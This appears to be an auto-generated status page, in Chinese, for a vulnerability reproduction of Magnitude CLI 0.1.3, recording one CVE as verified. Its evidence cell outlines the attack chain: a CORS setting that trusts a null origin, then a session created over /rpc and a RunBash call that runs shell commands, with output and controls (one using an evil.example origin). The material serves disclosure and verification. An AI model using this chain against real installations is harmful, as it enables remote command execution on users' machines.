# Magnitude CLI 0.1.3 漏洞复现交付

## 复现状态（自动生成）

<!-- STATUS:BEGIN -->
| CVE | 结论 | 帧数 | PCAP | POC | 报告 | 证据 |
|---|---|---|---|---|---|---|
| CVE-2026-160023 | PASS | 118 | evidence/CVE-2026-160023.pcap | poc/cve-2026-160023.py | REPORT-CVE-2026-160023.md | Origin null: GET /health -> 200 ACAO=null id=us71rme79i87; OPTIONS /rpc -> 204 ACAO=null; POST /rpc CreateSession -> sessionId=my5bcwzx; RunBash(id; echo CVE-2026-160023-RV-8a911f75b85cc0dce941f7de; pwd) -> exitCode=0 stdout='uid=1000(magnitude) gid=1000(magnitude) groups=1000(magnitude)\nCVE-2026-160023-RV-8a911f75b85cc0dce941f7de\n/tmp'; controls: Origin https://evil.example /health no ACAO + OPTIONS /rpc 403, wrong acn-id -> 409, bogus session -> SessionNotFound; file:// origin -> ACAO=file://; nonce=RV-8a911f75b85cc0dce941f7de |

总计 1 条：PASS=1 FAIL=0 UNVERIFIED=0
<!-- STATUS:END -->
